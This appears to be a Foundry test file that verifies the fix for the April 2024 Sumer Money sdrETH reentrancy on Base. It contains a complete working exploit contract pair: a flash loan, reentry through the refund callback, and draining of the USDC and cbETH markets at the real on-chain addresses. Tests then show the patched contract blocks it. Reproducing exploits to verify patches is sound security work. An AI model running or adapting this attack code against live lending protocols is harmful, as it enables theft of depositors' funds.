// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Sumer Money sdrETH reentrancy (Base, April 2024).
//
// The fix (patch/fix.diff) is the one Sumer shipped in its redeployed CEther: repayBorrowBehalf()
// runs repayBorrowBehalfInternal() FIRST and only then refunds the overpayment, and the refund
// call forwards a fixed 5300-gas stipend. The refund callback can no longer observe sdrETH with
// the repaid ETH counted both as cash and as an outstanding borrow, and it has too little gas to
// re-enter any market anyway.
//
// The patched runtime in patch/runtime/<address>.hex is the patched CEther source compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
// The sdrETH proxy delegatecalls into that implementation address.
//
// Run: _shared/run_poc.sh 2024-04-SumerMoney_exp --match-path test/SumerMoney_patch.sol -vv

interface IERC20 {
    function balanceOf(address owner) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
    function transfer(address to, uint256 value) external returns (bool);
}

interface IWETH is IERC20 {
    function withdraw(uint256 wad) external;
    function deposit() external payable;
}

interface IBalancerVault {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

interface crETH {
    function exchangeRateCurrent() external returns (uint256);
    function exchangeRateStored() external view returns (uint256);
    function mint() external payable;
    function borrow(uint256 borrowAmount) external returns (uint256);
    function redeemUnderlying(uint256 redeemAmount) external returns (uint256);
    function repayBorrowBehalf(address borrower) external payable;
    function borrowBalanceCurrent(address account) external returns (uint256);
    function balanceOf(address owner) external view returns (uint256);
}

interface ICErc20Delegate {
    function borrow(uint256 borrowAmount) external returns (uint256);
    function mint(uint256 mintAmount) external returns (uint256);
    function redeem(uint256 redeemTokens) external returns (uint256);
    function balanceOf(address owner) external view returns (uint256);
}

interface IClaimer {
    function claim(uint256[] calldata tokenIds) external;
    function agreementCount() external view returns (uint256);
}

IBalancerVault constant BALANCER = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
IWETH constant WETH = IWETH(payable(address(0x4200000000000000000000000000000000000006)));
IERC20 constant USDC = IERC20(0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913);
IERC20 constant CBETH = IERC20(0x2Ae3F1Ec7F1F5012CFEab0185bfc7aa3cf0DEc22);
crETH constant SDRETH = crETH(payable(address(0x7b5969bB51fa3B002579D7ee41A454AC691716DC)));
ICErc20Delegate constant SDRUSDC = ICErc20Delegate(0x142017b52c99d3dFe55E49d79Df0bAF7F4478c0c);
ICErc20Delegate constant SDRCBETH = ICErc20Delegate(0x6345aF6dA3EBd9DF468e37B473128Fd3079C4a4b);
IClaimer constant CLAIMER = IClaimer(0x549D0CdC753601fbE29f9DE186868429a8558E07);

/// The attack of test/SumerMoney_exp.sol (and of the Playground's synthetic exploit
/// SumerMoneyDrain), moved into its own contract so it can run against both versions.
/// `reentered` / `rateInWindow` are only bookkeeping for the assertions.
contract SumerAttack {
    Helper public helper;
    bool public reentered;
    uint256 public rateInWindow;

    function run() external {
        address[] memory tokens = new address[](2);
        tokens[0] = address(WETH);
        tokens[1] = address(USDC);
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = 150 ether;
        amounts[1] = 645_000 * 1e6;
        BALANCER.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(address[] memory, uint256[] memory amounts, uint256[] memory, bytes memory) external {
        WETH.withdraw(amounts[0]);
        SDRETH.mint{value: amounts[0]}();

        helper = new Helper{value: 1}();
        USDC.transfer(address(helper), amounts[1]);
        helper.borrow(amounts[1]);

        WETH.deposit{value: amounts[0]}();
        WETH.transfer(address(BALANCER), amounts[0]);
        USDC.transfer(address(BALANCER), amounts[1]);
    }

    /// The reentrant step, called by Helper.receive() from inside repayBorrowBehalf().
    function attack() external {
        reentered = true;
        rateInWindow = SDRETH.exchangeRateStored();
        SDRCBETH.borrow(CBETH.balanceOf(address(SDRCBETH)));
        SDRUSDC.borrow(USDC.balanceOf(address(SDRUSDC)) - 645_000 * 1e6);
        SDRETH.redeemUnderlying(150 ether);
        uint256[] memory tokenIds = new uint256[](2);
        tokenIds[0] = 309;
        tokenIds[1] = 310;
        CLAIMER.claim(tokenIds);
    }

    receive() external payable {}
}

contract Helper {
    address owner;

    constructor() payable {
        owner = msg.sender;
    }

    function borrow(uint256 amount) external {
        USDC.approve(address(SDRUSDC), amount);
        SDRUSDC.mint(amount);

        uint256 borrowAmount = address(SDRETH).balance;
        SDRETH.borrow(borrowAmount);

        SDRETH.repayBorrowBehalf{value: borrowAmount + 1}(address(this)); // reentrancy

        SDRUSDC.redeem(SDRUSDC.balanceOf(address(this)));
        uint256[] memory tokenIds = new uint256[](1);
        tokenIds[0] = 311; // the PoC's hard-coded id (#309, #310 are taken by attack())
        CLAIMER.claim(tokenIds);
        USDC.transfer(owner, USDC.balanceOf(address(this)));
    }

    receive() external payable {
        if (msg.value == 1) {
            owner.call(abi.encodeWithSignature("attack()"));
        }
    }
}

contract SumerMoneyPatchTest is Test {
    address constant CETHER_IMPL = 0x23811C17BAc40500deCD5FB92d4FEb972aE1E607;
    string constant PATCHED_RUNTIME = "patch/runtime/0x23811c17bac40500decd5fb92d4feb972ae1e607.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8548", 13_076_768);
        vm.label(address(SDRETH), "sdrETH");
        vm.label(CETHER_IMPL, "CEther implementation");
        vm.label(address(SDRUSDC), "sdrUSDC");
        vm.label(address(SDRCBETH), "sdrcbETH");
        vm.label(address(CLAIMER), "Timelock");
    }

    function _applyPatch() internal {
        vm.etch(CETHER_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttack() internal returns (SumerAttack attacker) {
        attacker = new SumerAttack{salt: keccak256("sumer-money-patch")}(); // CREATE2: the fork state has code at this test's CREATE address
        vm.deal(address(attacker), 1); // deal(address(this), 1) in the PoC: funds `new Helper{value: 1}()`
    }

    /// Control: on the original CEther the refund callback sees sdrETH's rate at ~2x and the
    /// attacker leaves with ~310,570 USDC + ~10.877 cbETH of the markets' liquidity.
    function test_vulnerable_drainsMarkets() public {
        uint256 usdcMarket = USDC.balanceOf(address(SDRUSDC));
        uint256 cbethMarket = CBETH.balanceOf(address(SDRCBETH));
        SumerAttack attacker = _newAttack();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: sdrETH rate inside the refund callback", attacker.rateInWindow(), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDC", USDC.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: attacker cbETH", CBETH.balanceOf(address(attacker)), 18);
        assertTrue(attacker.reentered(), "attack() ran inside repayBorrowBehalf");
        assertGt(attacker.rateInWindow(), 1.9e18, "rate ~2x inside the window");
        assertGt(USDC.balanceOf(address(attacker)), 310_000e6, "attacker took > 310k USDC");
        assertGt(CBETH.balanceOf(address(attacker)), 10 ether, "attacker took > 10 cbETH");
        assertLt(USDC.balanceOf(address(SDRUSDC)), usdcMarket - 310_000e6, "sdrUSDC drained");
        assertLt(CBETH.balanceOf(address(SDRCBETH)), cbethMarket - 10 ether, "sdrcbETH drained");
    }

    /// The same attack on the patched CEther: the refund only goes out after the repay and with
    /// 5300 gas, so attack() never runs; agreements #309/#310 are never created, the Helper's
    /// claim of the PoC's hard-coded #311 hits an empty agreement and the whole flash loan reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 usdcMarket = USDC.balanceOf(address(SDRUSDC));
        uint256 cbethMarket = CBETH.balanceOf(address(SDRCBETH));
        uint256 ethMarket = address(SDRETH).balance;
        SumerAttack attacker = _newAttack();
        vm.expectRevert(bytes("Not beneficiary"));
        attacker.run();
        assertEq(USDC.balanceOf(address(attacker)), 0, "no USDC for the attacker");
        assertEq(CBETH.balanceOf(address(attacker)), 0, "no cbETH for the attacker");
        assertEq(USDC.balanceOf(address(SDRUSDC)), usdcMarket, "sdrUSDC keeps its USDC");
        assertEq(CBETH.balanceOf(address(SDRCBETH)), cbethMarket, "sdrcbETH keeps its cbETH");
        assertEq(address(SDRETH).balance, ethMarket, "sdrETH keeps its ETH");
    }

    /// The block does not depend on the PoC's hard-coded agreement id. On the patched code
    /// attack() never creates agreements #309/#310, so the Helper's own redeem gets the next id
    /// instead of #311. Advancing the Timelock's agreementCount by 2 before the run gives that
    /// redeem id #311 again: the same call path then completes, attack() never executed, and the
    /// attacker ends with nothing (it even loses the 1 USDC unit of redeem rounding).
    function test_patched_callbackCannotReenter() public {
        _applyPatch();
        uint256 count = CLAIMER.agreementCount();
        assertEq(uint256(vm.load(address(CLAIMER), bytes32(uint256(7)))), count, "agreementCount slot");
        vm.store(address(CLAIMER), bytes32(uint256(7)), bytes32(count + 2));

        uint256 usdcMarket = USDC.balanceOf(address(SDRUSDC));
        uint256 cbethMarket = CBETH.balanceOf(address(SDRCBETH));
        SumerAttack attacker = _newAttack();
        // Without the reentrant step the attacker cannot close the flash loan on its own: its
        // 150 ETH deposit is never redeemed (that happened inside attack()), and redeeming the
        // Helper's sdrUSDC returns 644,999.999999 USDC (1 unit of rounding). Fund those two gaps so
        // the run can complete and the end state can be inspected.
        vm.deal(address(attacker), 150 ether + 1);
        deal(address(USDC), address(attacker), 1);
        attacker.run();
        Helper helper = attacker.helper();
        uint256 sdrEth = SDRETH.balanceOf(address(attacker));
        uint256 rate = SDRETH.exchangeRateCurrent();
        emit log_named_uint("patched: Timelock agreements created by the run", CLAIMER.agreementCount() - count - 2);
        emit log_named_decimal_uint("patched: attacker sdrETH (its own 150 ETH deposit)", sdrEth, 18);
        emit log_named_decimal_uint("patched: sdrETH exchange rate after the run", rate, 18);
        assertLe(sdrEth * rate / 1e18, 150 ether, "the deposit is worth no more than the 150 ETH put in");
        assertFalse(attacker.reentered(), "attack() did not run inside repayBorrowBehalf");
        assertEq(SDRETH.borrowBalanceCurrent(address(helper)), 0, "the Helper's borrow was repaid");
        assertEq(USDC.balanceOf(address(attacker)), 0, "no USDC profit");
        assertEq(CBETH.balanceOf(address(attacker)), 0, "no cbETH profit");
        assertGe(USDC.balanceOf(address(SDRUSDC)), usdcMarket, "no USDC borrowed out of sdrUSDC");
        assertEq(CBETH.balanceOf(address(SDRCBETH)), cbethMarket, "no cbETH borrowed out of sdrcbETH");
    }

    /// repayBorrowBehalf still works for honest users on the patched CEther: a third party repays
    /// a borrower's whole ETH debt with an overpayment and gets exactly the excess back.
    function test_patched_repayBorrowBehalfRefundsOverpayment() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        vm.deal(alice, 10 ether);
        vm.deal(bob, 5 ether);

        vm.startPrank(alice);
        SDRETH.mint{value: 10 ether}();
        SDRETH.borrow(1 ether);
        vm.stopPrank();
        assertEq(alice.balance, 1 ether, "alice received the borrowed ETH");

        uint256 owed = SDRETH.borrowBalanceCurrent(alice);
        assertGe(owed, 1 ether);
        uint256 rateBefore = SDRETH.exchangeRateCurrent();

        vm.prank(bob);
        SDRETH.repayBorrowBehalf{value: 2 ether}(alice);

        emit log_named_decimal_uint("patched: alice debt repaid by bob", owed, 18);
        emit log_named_decimal_uint("patched: bob paid net", 5 ether - bob.balance, 18);
        assertEq(SDRETH.borrowBalanceCurrent(alice), 0, "alice's debt is cleared");
        assertEq(bob.balance, 5 ether - owed, "bob paid exactly the debt; the 1 ETH excess came back");
        assertApproxEqRel(SDRETH.exchangeRateCurrent(), rateBefore, 1e12, "exchange rate unchanged by a repay");
    }
}
